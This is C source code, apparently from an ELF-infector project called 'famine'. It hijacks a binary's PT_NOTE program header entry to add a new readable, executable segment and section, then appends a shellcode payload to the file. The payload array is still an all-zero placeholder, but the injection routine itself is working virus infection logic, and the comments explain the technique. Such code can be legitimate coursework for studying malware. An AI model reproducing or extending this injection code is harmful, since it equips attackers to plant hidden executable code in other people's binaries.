
#include "includes/famine.h"
#include <stdlib.h>


/*
 * @detail This variable is an array who contain the opcode of our shellcode that
 *         will be injected on our custom section in the binary. At the moment
 *         where i write those line, ive didnt write the payload yet (that why ive only
 *         put \x00 on it)
 */
const u8_t	payload[] = {
	'\x00', '\x00', '\x00'
};
size_t payload_len = sizeof(payload) / sizeof(payload[0]);

/*
 * @name   replacePtNote
 * @brief  To let know that our new section exist, we must add our section
 *         entry to the ELF prgram header. We can theoriclly add it manually
 *         but that hard asf because if you add your new entry, you will move
 *         EVERY offset to every section/segment. So to avoid needing to recalculate
 *         eveery offset ive chose to hijack a PT_NOTE entry on the program header.
 *         It's possible because every entry on the program header is 64 bits (including
 *         padding) wide. The content of the segment (where the injected code lives) is
 *         appended after the copied .shstrtab and before the new section header table.
 * @param  stream the stream where to write our entry on the program header
 * @param  info the struct who carry every information about the ELF file
 * @param  new_segment the struct who carry every information about the new
 *         segment like is virtual address, his size and more
 * @return The index of section on the program header table or -1 in case of error
 */
int	replacePtNote(FILE *stream, t_elf64 **info, const Elf64_Phdr new_segment)
{
	int			index = 0;
	long		saved_pos;

	if (!stream || !*info || !(*info)->program_header)
		return (-1);
	saved_pos = ftell(stream);
	if (saved_pos < 0)
		return (-1);
	for (t_ll *node = (*info)->program_header ; node ; node = node->next)
	{
		Elf64_Phdr *ph = node->data;

		if (ph->p_type == PT_NOTE)
		{
			*ph = new_segment;
			if (fseek(stream, (long)((*info)->header.e_phoff
					+ (u64_t)index * (*info)->header.e_phentsize), SEEK_SET) != 0)
				return (-1);
			if (fwrite(ph, sizeof(char), sizeof(Elf64_Phdr), stream)
				!= sizeof(Elf64_Phdr) || ferror(stream))
				return (-1);
			if (fseek(stream, saved_pos, SEEK_SET) != 0)
				return (-1);
			return (index);
		}
		index++;
	}
	fprintf(stderr, "Error: Cannot find a PT_NOTE section on program header\n");
	return (-1);
}
/*
 * @name   writePayload
 * @brief  This function is charged to added the new section on the file
 * @param  stream the stream where the file is
 * @param  info the struct where every info of the ELF are stored
 * @return True if the new segment have been create on the file, false if it not
 */
bool	writePayload(FILE *stream, t_elf64 **info)
{
	Elf64_Phdr	new_segment = { 0 };
	Elf64_Shdr	new_section = { 0 };
	Elf64_Shdr	*shdr = NULL;
	t_ll		*node = NULL;
	long		current;
	size_t		padding;
	int			ph_index;

	// Initialize our segment
	new_segment.p_type = PT_LOAD;
	new_segment.p_flags = PF_R | PF_X;
	new_segment.p_offset = calculate_align(*(*info)->filesize, 0x1000);
	new_segment.p_vaddr  = calculate_vaddr(*info);
	new_segment.p_paddr = new_segment.p_vaddr;
	new_segment.p_filesz = payload_len;
	new_segment.p_memsz = payload_len;
	new_segment.p_align = 0x1000; // Page size 4096

	// Initialize our section
	new_section.sh_name = (*info)->name_idx;
	new_section.sh_type = SHT_PROGBITS;
	new_section.sh_flags = SHF_ALLOC | SHF_EXECINSTR;
	new_section.sh_offset = new_segment.p_offset;
	new_section.sh_size = new_segment.p_filesz;
	new_section.sh_addr = new_segment.p_vaddr;
	new_section.sh_addralign = 0x10;

	node = createEmptyNode();
	if (!node)
		return (false);
	shdr = malloc(sizeof(Elf64_Shdr));
	if (!shdr)
	{
		free(node);
		return (false);
	}
	*shdr = new_section;
	node->data = shdr;

	if (fseek(stream, 0, SEEK_END) != 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	current = ftell(stream);
	if (current < 0 || (u64_t)current > new_segment.p_offset)
	{
		free(shdr);
		free(node);
		return (false);
	}
	padding = (size_t)(new_segment.p_offset - (u64_t)current);
	if (!addpadding(stream, padding))
	{
		free(shdr);
		free(node);
		return (false);
	}
	if (fwrite(payload, sizeof(char), payload_len, stream) != payload_len
		|| ferror(stream))
	{
		free(shdr);
		free(node);
		return (false);
	}
	current = ftell(stream);
	if (current < 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	*(*info)->filesize = (size_t)current;
	ph_index = replacePtNote(stream, info, new_segment);
	if (ph_index < 0)
	{
		free(shdr);
		free(node);
		return (false);
	}
	appendNodeEnd(&(*info)->section_header, node);
	(*info)->header.e_shnum = (*info)->header.e_shnum + 1;
	return (true);
}
